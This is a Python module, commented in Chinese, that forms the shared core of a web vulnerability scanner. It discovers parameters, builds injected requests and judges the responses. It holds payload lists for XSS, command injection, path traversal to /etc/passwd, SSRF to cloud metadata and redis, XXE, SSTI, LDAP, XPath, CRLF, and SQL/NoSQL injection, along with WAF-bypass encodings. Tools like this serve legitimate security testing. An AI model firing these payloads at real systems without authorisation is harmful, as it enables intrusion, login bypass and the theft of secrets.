# -*- coding: utf-8 -*-
"""vuln_common.py —— 通用漏洞探测层

在 sqli_common 之上再包一层：参数自动发现、注入变形、响应比对、证据判定。
所有"注入类"脚本共用这一套，所以新加一类漏洞只要写 payload 表和判定规则。

设计目标：调用者只需要一个 URL。
"""
import os
import re
import sys
import time
import html
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from sqli_common import *   # noqa: F401,F403  复用 http/Resp/编码/画表/输出


# ============================================================
# 一、参数自动发现
# ============================================================

COMMON_PARAMS = [
    "id", "q", "s", "search", "keyword", "query", "name", "user", "username",
    "file", "filename", "path", "page", "url", "u", "target", "host", "domain",
    "redirect", "next", "return", "cmd", "command", "exec", "xml", "data",
    "input", "content", "title", "email", "msg", "text", "lang", "cat",
]


def split_url(url):
    """把 url 拆成 (基址含路径, 有序参数表, 片段)"""
    p = urllib.parse.urlsplit(url)
    base = urllib.parse.urlunsplit((p.scheme, p.netloc, p.path, "", ""))
    pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
    return base, pairs, p.fragment


import urllib.request as _ur


class _NoRedirect(_ur.HTTPRedirectHandler):
    """看 302 本身，别让它跳走 —— 头注入就藏在 302 的响应头里。"""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_noredirect(url, timeout=10, headers=None, cookies=None, proxy=None):
    """发一次请求，遇到 302 就停在 302，把响应头原样带回来。"""
    h = dict(headers or {})
    if cookies:
        h["Cookie"] = "; ".join("%s=%s" % (k, v) for k, v in cookies.items())
    t0 = time.time()
    try:
        req = _ur.Request(url, headers=h)
        if proxy:
            op = _ur.build_opener(_ur.ProxyHandler({"http": proxy, "https": proxy}),
                                  _NoRedirect)
        else:
            op = _ur.build_opener(_NoRedirect)
        with op.open(req, timeout=timeout) as resp:
            raw = resp.read().decode("utf-8", "replace")
            return Resp(resp.status, dict(resp.headers), raw, time.time() - t0, url)
    except _ur.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
        return Resp(e.code, dict(e.headers), body, time.time() - t0, url)
    except Exception as e:
        kind = classify_net_error(e)
        print("[net:%s] 请求失败: %s (%s)" % (kind, url[:120], e), file=sys.stderr)
        return Resp(0, {}, str(e), time.time() - t0, url, error_kind=kind, error=str(e))


def _soft(v):
    """只把 url 里非法的字符补编码：空格、控制字符。
    已经写好的 %XX 序列保持原样，这样 payload 表里的 %0d%0a 还能用。"""
    out = []
    for ch in v:
        o = ord(ch)
        if ch == " ":
            out.append("%20")
        elif o < 0x20 or o == 0x7f:
            out.append("%%%02X" % o)
        else:
            out.append(ch)
    return "".join(out)


def build_url(url, param, value):
    """把 url 里 param 的值换成 value；没有这个参数就追加。
    value 里已经带 % 的当作已编码，原样放进去。"""
    base, pairs, _ = split_url(url)
    out, hit = [], False
    for k, v in pairs:
        if k == param:
            out.append((k, value)); hit = True
        else:
            out.append((k, v))
    if not hit:
        out.append((param, value))
    parts = []
    for k, v in out:
        if isinstance(v, str) and "%" in v:
            parts.append(urllib.parse.quote(k, safe="") + "=" + _soft(v))
        else:
            parts.append(urllib.parse.quote(k, safe="") + "=" + urllib.parse.quote(v, safe=""))
    q = "&".join(parts)
    return base + ("?" + q if q else "")


def discover_params(url, limit=6):
    """返回要试的参数名列表。URL 自带参数优先，没有就猜常见的。"""
    _, pairs, _ = split_url(url)
    names = []
    for k, _v in pairs:
        if k not in names:
            names.append(k)
    if names:
        return names[:limit], True
    return COMMON_PARAMS[:limit], False


# ============================================================
# 二、一次探测的上下文
# ============================================================

class Probe(object):
    """拿着 url 和参数名，负责原始值/注入值两次请求的对比。"""

    def __init__(self, url, param=None, headers=None, cookies=None,
                 timeout=10, proxy=None, method="GET", data=None, delay=0.0):
        self.url = url
        self.headers = headers or {}
        self.cookies = cookies or {}
        self.timeout = timeout
        self.proxy = proxy
        self.method = method
        self.data = data
        self.delay = delay
        self.guessed = False
        if param:
            self.params = [x for x in param.split(",") if x]
        else:
            self.params, self.guessed = discover_params(url)
            if not self.guessed:
                self.params = self.params[:4]

    def send(self, param, value, method=None, data=None, headers=None, **kw):
        u = build_url(self.url, param, value)
        if self.delay:
            time.sleep(self.delay)
        h = dict(self.headers)
        h.update(headers or {})
        kw.setdefault("allow_redirects", True)
        return http(u, method=method or self.method,
                    data=data if data is not None else self.data,
                    headers=h, cookies=self.cookies,
                    timeout=self.timeout, proxy=self.proxy, **kw)

    def base_value(self, param):
        _, pairs, _ = split_url(self.url)
        for k, v in pairs:
            if k == param:
                return v if v else "1"
        return "1"

    def baseline(self, param):
        return self.send(param, self.base_value(param))


def sim_of(a, b):
    if a.status == 0 or b.status == 0:
        return 0.0
    return sim(a.text, b.text)


def summarize(base, r):
    return {
        "status": "%d→%d" % (base.status, r.status),
        "len": "%d→%d" % (base.length, r.length),
        "sim": round(sim_of(base, r), 3),
        "ms": int(r.elapsed * 1000),
        "changed": (r.status != base.status or abs(r.length - base.length) > 8
                    or sim_of(base, r) < 0.985),
    }


# ============================================================
# 三、变形（一个开关控制"要不要绕过"）
# ============================================================

def variants(payload):
    out = [("原文", payload)]
    out.append(("URL 编码", urllib.parse.quote(payload, safe="")))
    out.append(("双重 URL", urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")))
    out.append(("HTML 实体", "".join("&#%d;" % ord(c) if c in "<>\"'&" else c for c in payload)))
    out.append(("大小写交替", "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(payload))))
    if " " in payload:
        out.append(("空格转注释", payload.replace(" ", "/**/")))
        out.append(("空格转 %09", payload.replace(" ", "%09")))
    return out



# ============================================================
# 四、各漏洞的探针表
# ============================================================

XSS_PAYLOADS = [
    ("script 标签", "<script>alert(1)</script>"),
    ("svg onload", "\"><svg onload=alert(1)>"),
    ("img onerror", "'><img src=x onerror=alert(1)>"),
    ("details ontoggle", "<details open ontoggle=alert(1)>"),
    ("属性闭合", "\" autofocus onfocus=alert(1) x=\""),
    ("伪协议", "javascript:alert(1)"),
]
XSS_SINK = re.compile(r"(<script[^>]*>.*?</script>|<[^>]+on\w+\s*=)", re.I | re.S)

CMD_PAYLOADS = [
    ("分号", ";echo W7XK;"),
    ("管道", "|echo W7XK"),
    ("反引号", "`echo W7XK`"),
    ("美元括号", "$(echo W7XK)"),
    ("与运算", "&&echo W7XK"),
    ("换行", "\necho W7XK\n"),
    ("分号 id", "; id ;"),
]
CMD_TIME = [
    ("Linux sleep 5", ";sleep 5;"),
    ("管道 sleep 5", "|sleep 5"),
    ("Windows ping", "& ping -n 6 127.0.0.1 &"),
    ("子壳 sleep", "$(sleep 5)"),
]


TRAV_PAYLOADS = [
    ("../ ×4", "../../../../etc/passwd"),
    ("../ ×8", "../../../../../../../../etc/passwd"),
    ("....// 绕过", "....//....//....//....//etc/passwd"),
    ("编码 ../", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
    ("双重编码", "%252e%252e%252f%252e%252e%252fetc%252fpasswd"),
    ("反斜杠 Windows", "..\\..\\..\\..\\windows\\win.ini"),
    ("绝对路径", "/etc/passwd"),
    ("php filter", "php://filter/convert.base64-encode/resource=index.php"),
]
TRAV_MARKS = [
    ("passwd", re.compile(r"root:[x*]?:0:0:")),
    ("win.ini", re.compile(r"\[(fonts|extensions|mci extensions)\]", re.I)),
    ("shadow", re.compile(r"^(root|daemon):\$", re.M)),
    ("nginx conf", re.compile(r"server\s*\{|listen\s+80", re.I)),
]

SSRF_PAYLOADS = [
    ("回环 80", "http://127.0.0.1:80/"),
    ("回环 22", "http://127.0.0.1:22/"),
    ("localhost", "http://localhost/"),
    ("云元数据", "http://169.254.169.254/latest/meta-data/"),
    ("file 协议", "file:///etc/passwd"),
    ("dict 协议", "dict://127.0.0.1:6379/info"),
    ("gopher 协议", "gopher://127.0.0.1:6379/_INFO"),
    ("十进制 IP", "http://2130706433/"),
]
SSRF_MARKS = [
    ("云元数据", re.compile(r"(ami-id|instance-id|security-credentials|meta-data)", re.I)),
    ("redis", re.compile(r"(redis_version|# Server|role:master)", re.I)),
    ("sshd", re.compile(r"SSH-2\.0-")),
    ("passwd", re.compile(r"root:[x*]?:0:0:")),
    ("内网页面", re.compile(r"(<title>[^<]*(nginx|apache|IIS|dashboard))", re.I)),
]


SSTI_PAYLOADS = [
    ("双花括号", "{{7*7}}"),
    ("美元花括号", "${7*7}"),
    ("JSP 表达式", "<%= 7*7 %>"),
    ("井号花括号", "#{7*7}"),
    ("Ruby 表达式", "@(7*7)"),
    ("星号花括号", "*{7*7}"),
    ("字符串乘法", "{{7*'7'}}"),
]
SSTI_MARKS = ["49", "7777777"]

XXE_TEMPLATE = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "%s">]>
<root><name>&xxe;</name></root>"""
XXE_FILES = ["file:///etc/passwd", "file:///c:/windows/win.ini",
             "php://filter/convert.base64-encode/resource=/etc/passwd"]

LDAP_PAYLOADS = [
    ("通配", "*"),
    ("闭合通配", "*)(uid=*"),
    ("永真", "admin)(&(1=1)"),
    ("空字节", "*))%00"),
    ("或运算", ")(|(cn=*)"),
]
XPATH_PAYLOADS = [
    ("永真", "' or '1'='1"),
    ("闭合", "x'] | //* | a['"),
    ("永真2", "1' or '1'='1' or '1'='1"),
]
CRLF_PAYLOADS = [
    ("百分号换行", "%0d%0aX-Injected: W7XK"),
    ("真实换行", "\r\nX-Injected: W7XK"),
    ("双编码", "%250d%250aX-Injected: W7XK"),
]



# ============================================================
# 五、判定小工具
# ============================================================

def reflected(resp, needle):
    return needle in resp.text


def encoded_reflect(resp, needle):
    """被 HTML 实体化后出现 —— 说明有反射但做了编码"""
    esc = html.escape(needle, quote=True)
    esc2 = html.escape(needle, quote=False)
    if esc != needle and esc in resp.text:
        return esc
    if esc2 != needle and esc2 in resp.text:
        return esc2
    return None


def time_gain(base, r, seconds):
    return (r.elapsed - base.elapsed) >= seconds * 0.6


def find_mark(text, marks):
    for name, rx in marks:
        m = rx.search(text)
        if m:
            return name, m.group(0)[:80]
    return None, None


def snippet(text, needle, width=60):
    i = text.find(needle)
    if i < 0:
        return ""
    a = max(0, i - width // 2)
    return text[a:a + width].replace("\n", " ").strip()


LEVEL = {"high": "确认", "mid": "疑似", "low": "线索", "no": "未发现"}


def verdict(level, cat, name, param, payload, evidence):
    return {"level": level, "cat": cat, "name": name, "param": param,
            "payload": payload, "evidence": evidence}


def print_verdicts(rows, title="结论"):
    if not rows:
        info("没发现。可能真没有，也可能是被 WAF 拦了（先跑「WAF 指纹」）。")
        return
    info(BOLD + title + RESET)
    data = []
    for r in rows:
        data.append([LEVEL.get(r["level"], r["level"]), r["name"], r["param"],
                     r["payload"][:34], (r["evidence"] or "")[:52]])
    print(table(data, ["级别", "漏洞", "参数", "命中位置", "证据"]))


def category_meta():
    return [
        ("sql",       "SQL 注入",             "参数拼进 SQL 语句，报错/回显/盲注都可能"),
        ("nosql",     "NoSQL 注入",           "参数当对象用，能塞操作符"),
        ("xss",       "XSS 跨站脚本",         "输入原样回到页面，没做 HTML 编码"),
        ("cmd",       "命令注入",             "参数进了系统命令，能带出回显或延迟"),
        ("traversal", "路径穿越/任意文件读取", "参数当文件名用，能用 ../ 跳出目录"),
        ("ssrf",      "SSRF 服务端请求伪造",   "参数当 URL 用，能让服务器访问内网"),
        ("ssti",      "模板注入",             "输入进了模板引擎，7*7 会算成 49"),
        ("xxe",       "XXE 外部实体",         "接口收 XML，实体能读本地文件"),
        ("ldap",      "LDAP 注入",            "登录/查询参数进了 LDAP 过滤器"),
        ("xpath",     "XPath 注入",           "参数进了 XPath 查询"),
        ("crlf",      "CRLF/响应头注入",       "换行符进了响应头，能插自定义头"),
        ("logic",     "越权/逻辑漏洞",         "改 id、改价格、跳过校验这类"),
    ]


# ============================================================
# 七、命令行外壳 —— 所有注入脚本共用，保证"只填一个 URL"
# ============================================================
import argparse


def base_parser(desc):
    ap = argparse.ArgumentParser(
        description=desc, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", required=True,
                    help="目标地址，例 http://127.0.0.1:8899/vuln/xss?q=hi")
    ap.add_argument("--param", default="",
                    help="只测这些参数（逗号分隔）；不填自动猜最常见的几个")
    ap.add_argument("--method", default="GET", choices=["GET", "POST"],
                    help="默认 GET；POST 时配合 --data")
    ap.add_argument("--data", default=None,
                    help="POST 的 body，例 'id=1&name=x'；不填则参数都在 URL 上")
    ap.add_argument("--header", action="append", default=[],
                    help="额外请求头，格式 K:V，可重复写多次")
    ap.add_argument("--cookie", default="", help="Cookie 字符串")
    ap.add_argument("--timeout", type=float, default=10.0, help="单次超时秒，默认 10")
    ap.add_argument("--proxy", default=None, help="走代理，例 http://127.0.0.1:8080")
    ap.add_argument("--all-params", action="store_true", help="测全部参数，不截断")
    ap.add_argument("--json", dest="json_out", default="", help="结果另存为 json")
    ap.add_argument("--quiet", action="store_true", help="少打印")
    return ap


def headers_of(args):
    h = {}
    for item in args.header or []:
        if ":" in item:
            k, v = item.split(":", 1)
            h[k.strip()] = v.strip()
    return h


def cookies_of(args):
    out = {}
    for seg in (args.cookie or "").split(";"):
        if "=" in seg:
            k, v = seg.split("=", 1)
            out[k.strip()] = v.strip()
    return out


def mk_probe(args, delay=0.0, method=None):
    p = Probe(args.url, param=args.param, headers=headers_of(args),
              cookies=cookies_of(args), timeout=args.timeout, proxy=args.proxy,
              method=method or args.method, data=args.data, delay=delay)
    if args.param:
        p.params = [x for x in args.param.split(",") if x]
    return p


def done(rows, args, title="结论"):
    print_verdicts(rows, title)
    if getattr(args, "json_out", ""):
        json_out(rows, args.json_out)  # 修正参数顺序：json_out(obj, path)
        info("结果已写入 " + args.json_out)
    return 0


def param_line(p):
    return "参数: %s%s" % (", ".join(p.params) or "(无)",
                          "  （自动猜的）" if p.guessed else "")


# ============================================================
# 八、内置快速检测：给"一键体检"用，不用另开脚本
# ============================================================

SQL_ERR_RX = re.compile(
    r"(SQL syntax|mysql_fetch|You have an error in your SQL|ORA-[0-9]{5}"
    r"|SQLite3::|PostgreSQL.*ERROR|Microsoft OLE DB|Unclosed quotation"
    r"|quoted string not properly terminated|SQLSTATE)", re.I)


def quick_sql(p):
    """一把梭判 SQL 注入：报错 -> 布尔差异 -> UNION 定列。"""
    rows = []
    for param in p.params:
        base = p.baseline(param)
        if base.status == 0:
            continue
        bval = p.base_value(param)

        for pl in ["'", "\"'\"", "' AND 1=1-- -", "') AND 1=1-- -"]:
            r = p.send(param, bval + pl)
            if r.status == 0:
                continue
            m = SQL_ERR_RX.search(r.text or "")
            if m and not SQL_ERR_RX.search(base.text or ""):
                rows.append(verdict("high", "sql", "SQL 报错注入", param, bval + pl,
                                    m.group(0)[:46]))
                break

        a = p.send(param, bval + "' AND 1=1-- -")
        b = p.send(param, bval + "' AND 1=2-- -")
        if a.status and b.status and a.text != b.text:
            gap = abs(len(a.text) - len(b.text))
            if gap > max(20, int(len(b.text) * 0.05)):
                rows.append(verdict("mid", "sql", "疑似布尔盲注（真假响应不同）",
                                    param, bval + "' AND 1=2-- -",
                                    "真 %d 字节 / 假 %d 字节" % (len(a.text), len(b.text))))

        for n in range(1, 7):
            nums = [str(i + 1) for i in range(n)]
            pl = "' UNION SELECT " + ",".join(nums) + "-- -"
            r = p.send(param, bval + pl)
            if r.status == 0:
                continue
            fresh = [x for x in nums if x not in (base.text or "")]
            if fresh and all(x in (r.text or "") for x in fresh):
                rows.append(verdict("high", "sql", "UNION 注入（%d 列）" % n,
                                    param, bval + pl, "页面出现 " + ",".join(fresh)))
                break
    return rows


NOSQL_LOGIN = re.compile(r'"login"\s*:\s*true', re.I)


def quick_nosql(p):
    """判 NoSQL 注入：塞操作符后登录态变了。"""
    rows = []
    for param in p.params:
        base = p.baseline(param)
        if base.status == 0:
            continue
        bval = p.base_value(param)
        if NOSQL_LOGIN.search(base.text or ""):
            continue
        for pl in ['{"$ne":""}', '{"$gt":""}', '{"$regex":".*"}',
                   '{"$ne":null}', 'user[$ne]=x']:
            r = p.send(param, pl)
            if r.status == 0:
                continue
            if NOSQL_LOGIN.search(r.text or ""):
                rows.append(verdict("high", "nosql", "NoSQL 操作符注入",
                                    param, pl, snippet(r.text, "login", 40)))
                break
    return rows
